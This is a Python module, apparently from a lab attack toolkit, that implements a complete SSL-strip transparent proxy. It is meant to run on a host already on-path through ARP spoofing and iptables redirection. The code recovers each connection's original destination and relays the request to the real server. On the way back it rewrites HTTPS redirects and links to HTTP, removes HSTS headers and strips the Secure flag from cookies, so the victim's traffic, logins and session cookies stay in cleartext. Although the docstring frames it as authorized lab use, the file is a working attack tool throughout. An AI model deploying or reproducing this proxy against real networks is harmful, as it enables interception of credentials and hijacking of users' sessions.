"""SSL-strip engine: a transparent HTTP proxy that keeps a client on HTTP.

Authorized lab use only. This implements the third attack (SSL strip) as a
small transparent proxy. It assumes the attacker is already on-path (ARP) and
that the client's forwarded port-80 traffic is redirected here by an iptables
REDIRECT rule the controller journals.

Per client connection: the real server is recovered via ``SO_ORIGINAL_DST``, the
client's plaintext request is forwarded to that server over TLS, and the server's
response is "stripped" on the way back -- the HTTP->HTTPS upgrade is removed so
the client never leaves cleartext:

  * ``Location: https://...`` -> ``http://...`` (defeats the 301/302 upgrade),
  * ``https://<target-host>...`` -> ``http://...`` rewritten in the body,
  * ``Strict-Transport-Security`` dropped (a stray HSTS header can't re-arm),
  * optionally the ``Secure`` flag stripped from ``Set-Cookie``.

This does NOT break TLS. It only works against a client that starts on HTTP and
follows the redirect, with no HSTS-preload and no certificate pinning -- which is
why it is demonstrated against a deliberately strippable mock app. ``strip_response``
is a pure function kept separate from the socket I/O so it can be reasoned about
and tested on its own.
"""

from __future__ import annotations

import re
import socket
import struct
import threading
from dataclasses import dataclass
from typing import Callable

from ..errors import WorkerError

# SO_ORIGINAL_DST on Linux (netfilter); value of the getsockopt optname.
_SO_ORIGINAL_DST = 80
_SECURE_COOKIE_RE = re.compile(rb";\s*Secure", re.IGNORECASE)
_MAX_HEADER_BYTES = 65536


@dataclass(frozen=True)
class StripParams:
    """Inputs for one strip-proxy run.

    ``upstream_host`` is the fallback server used when the original destination
    cannot be recovered (no NAT REDIRECT in front, e.g. a local test); normally
    it is the lab VPS IP. The proxy talks to the server on ``upstream_port`` and,
    when ``upstream_tls`` is set, wraps that leg in TLS with ``target_host`` as
    the SNI/verification name.
    """

    listen_host: str = "0.0.0.0"
    listen_port: int = 10000
    target_host: str = ""
    upstream_host: str = ""
    upstream_port: int = 443
    upstream_tls: bool = True
    verify_upstream: bool = False
    strip_secure_cookie: bool = True
    iface: str = ""
    accept_timeout_s: float = 0.5
    connect_timeout_s: float = 5.0
    io_timeout_s: float = 10.0


@dataclass(frozen=True)
class StripEvent:
    ts: float
    client_ip: str
    host: str
    path: str
    n_rewrites: int
    hsts_removed: bool


# -- pure response rewriting ---------------------------------------------------


def _split_head(head: bytes) -> tuple[bytes, list[bytes]]:
    """Split a header block (ending in CRLFCRLF) into start-line + header lines."""
    lines = head.split(b"\r\n")
    start = lines[0] if lines else b""
    headers = [line for line in lines[1:] if line]
    return start, headers


def _rebuild_head(start: bytes, headers: list[bytes]) -> bytes:
    return start + b"\r\n" + b"\r\n".join(headers) + b"\r\n\r\n"


def strip_response(
    head: bytes,
    body: bytes,
    *,
    target_host: str,
    strip_secure_cookie: bool = False,
) -> tuple[bytes, bytes, int, bool]:
    """Rewrite one HTTP response so the client stays on HTTP.

    Pure: ``(head, body) -> (new_head, new_body, n_rewrites, hsts_removed)``.
    ``head`` ends with CRLFCRLF. Chunked bodies are passed through unchanged
    (rewriting them would corrupt the chunk sizes); headers are still rewritten.
    """
    start, headers = _split_head(head)
    try:
        thost = target_host.encode("ascii") if target_host else b""
    except UnicodeEncodeError:
        thost = target_host.encode("idna")

    new_headers: list[bytes] = []
    hsts_removed = False
    rewrites = 0
    chunked = False

    for line in headers:
        name, _, value = line.partition(b":")
        lname = name.strip().lower()
        if lname == b"strict-transport-security":
            hsts_removed = True
            continue
        if lname == b"content-length":
            continue  # recomputed below
        if lname == b"connection":
            continue  # forced to close below
        if lname == b"transfer-encoding" and b"chunked" in value.lower():
            chunked = True
        if lname == b"location":
            new_value = value.replace(b"https://", b"http://")
            if new_value != value:
                rewrites += 1
            line = name + b":" + new_value
        if lname == b"set-cookie" and strip_secure_cookie:
            line = _SECURE_COOKIE_RE.sub(b"", line)
        new_headers.append(line)

    if chunked:
        new_body = body
    else:
        new_body = body
        if thost:
            pattern = b"https://" + thost
            count = new_body.count(pattern)
            if count:
                new_body = new_body.replace(pattern, b"http://" + thost)
                rewrites += count
        new_headers.append(b"Content-Length: " + str(len(new_body)).encode("ascii"))

    new_headers.append(b"Connection: close")
    return _rebuild_head(start, new_headers), new_body, rewrites, hsts_removed


# -- request helpers -----------------------------------------------------------


def _content_length(head: bytes) -> int:
    for line in head.split(b"\r\n"):
        name, _, value = line.partition(b":")
        if name.strip().lower() == b"content-length":
            try:
                return max(0, int(value.strip()))
            except ValueError:
                return 0
    return 0


def _read_request(sock: socket.socket) -> tuple[bytes, bytes] | None:
    """Read one HTTP request: head (through CRLFCRLF) plus a length-bounded body."""
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = sock.recv(4096)
        if not chunk:
            break
        buf += chunk
        if len(buf) > _MAX_HEADER_BYTES:
            break
    if b"\r\n\r\n" not in buf:
        return None
    head, _, rest = buf.partition(b"\r\n\r\n")
    head += b"\r\n\r\n"
    body = rest
    length = _content_length(head)
    while len(body) < length:
        chunk = sock.recv(4096)
        if not chunk:
            break
        body += chunk
    return head, body


def _force_request_close(head: bytes) -> bytes:
    start, headers = _split_head(head)
    kept = [
        line
        for line in headers
        if line.split(b":", 1)[0].strip().lower()
        not in (b"connection", b"proxy-connection")
    ]
    kept.append(b"Connection: close")
    return _rebuild_head(start, kept)


def _request_info(head: bytes) -> tuple[str, str]:
    start, headers = _split_head(head)
    parts = start.split(b" ")
    path = parts[1].decode("latin1", "replace") if len(parts) > 1 else ""
    host = ""
    for line in headers:
        name, _, value = line.partition(b":")
        if name.strip().lower() == b"host":
            host = value.strip().decode("latin1", "replace")
            break
    return host, path


def _read_response(sock: socket.socket) -> tuple[bytes, bytes]:
    """Read a whole response until EOF (the request forced Connection: close)."""
    data = b""
    while True:
        try:
            chunk = sock.recv(8192)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    if b"\r\n\r\n" not in data:
        return data, b""
    head, _, body = data.partition(b"\r\n\r\n")
    return head + b"\r\n\r\n", body


# -- socket plumbing -----------------------------------------------------------


def original_destination(sock: socket.socket) -> tuple[str, int] | None:
    """Recover the pre-REDIRECT destination (Linux SO_ORIGINAL_DST)."""
    try:
        packed = sock.getsockopt(socket.SOL_IP, _SO_ORIGINAL_DST, 16)
    except (OSError, AttributeError):
        return None
    port = struct.unpack("!H", packed[2:4])[0]
    ip = socket.inet_ntoa(packed[4:8])
    return ip, port


def _connect_upstream(host: str, params: StripParams) -> socket.socket:
    raw = socket.create_connection(
        (host, params.upstream_port), timeout=params.connect_timeout_s
    )
    raw.settimeout(params.io_timeout_s)
    if not params.upstream_tls:
        return raw
    import ssl

    context = ssl.create_default_context()
    if not params.verify_upstream:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    server_name = params.target_host or host
    return context.wrap_socket(raw, server_hostname=server_name)


def _handle_connection(
    client: socket.socket,
    client_ip: str,
    params: StripParams,
    on_strip: Callable[[StripEvent], None] | None,
    now: float,
) -> None:
    upstream: socket.socket | None = None
    try:
        client.settimeout(params.io_timeout_s)
        request = _read_request(client)
        if request is None:
            return
        head, body = request
        host, path = _request_info(head)

        destination = original_destination(client)
        upstream_host = destination[0] if destination else params.upstream_host
        if not upstream_host:
            raise WorkerError("no upstream: SO_ORIGINAL_DST unavailable and no fallback")

        upstream = _connect_upstream(upstream_host, params)
        upstream.sendall(_force_request_close(head) + body)

        resp_head, resp_body = _read_response(upstream)
        new_head, new_body, rewrites, hsts_removed = strip_response(
            resp_head,
            resp_body,
            target_host=params.target_host,
            strip_secure_cookie=params.strip_secure_cookie,
        )
        client.sendall(new_head + new_body)

        if on_strip is not None and (rewrites or hsts_removed):
            on_strip(
                StripEvent(now, client_ip, host, path, rewrites, hsts_removed)
            )
    except (OSError, WorkerError):
        # One bad connection must never take the worker down.
        pass
    finally:
        if upstream is not None:
            try:
                upstream.close()
            except OSError:
                pass
        try:
            client.close()
        except OSError:
            pass


def _bind_listener(host: str, port: int) -> socket.socket:
    """Create a listening socket, dual-stack when IPv6 is available."""
    want_dual = host in ("", "0.0.0.0", "::")
    if want_dual or ":" in host:
        ipv6: socket.socket | None = None
        try:
            ipv6 = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            ipv6.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                ipv6.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
            except OSError:
                pass
            ipv6.bind(("::" if want_dual else host, port))
            return ipv6
        except OSError as exc:
            if ipv6 is not None:
                ipv6.close()
            if not want_dual:
                raise WorkerError(
                    f"ssl_strip could not bind [{host}]:{port}: {exc}"
                ) from exc
    ipv4 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ipv4.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        ipv4.bind((host if host != "::" else "0.0.0.0", port))
    except OSError as exc:
        ipv4.close()
        raise WorkerError(
            f"ssl_strip could not bind {host}:{port}: {exc}"
        ) from exc
    return ipv4


def run_strip_proxy(
    params: StripParams,
    stop_event: threading.Event,
    heartbeat: Callable[[], None],
    on_strip: Callable[[StripEvent], None] | None = None,
    clock=None,
) -> None:
    """Accept redirected HTTP connections and strip each response. Restores nothing.

    The only host change (the REDIRECT rule) is journalled by the controller;
    this loop owns just the listening socket and closes it on stop.
    """
    import time

    listener = _bind_listener(params.listen_host, params.listen_port)
    listener.listen(64)
    listener.settimeout(params.accept_timeout_s)
    heartbeat()
    try:
        while not stop_event.is_set():
            heartbeat()
            try:
                client, addr = listener.accept()
            except socket.timeout:
                continue
            except OSError:
                if stop_event.is_set():
                    break
                continue
            now = clock.now() if clock is not None else time.time()
            worker = threading.Thread(
                target=_handle_connection,
                args=(client, addr[0], params, on_strip, now),
                name="ssl-strip-conn",
                daemon=True,
            )
            worker.start()
    finally:
        try:
            listener.close()
        except OSError:
            pass
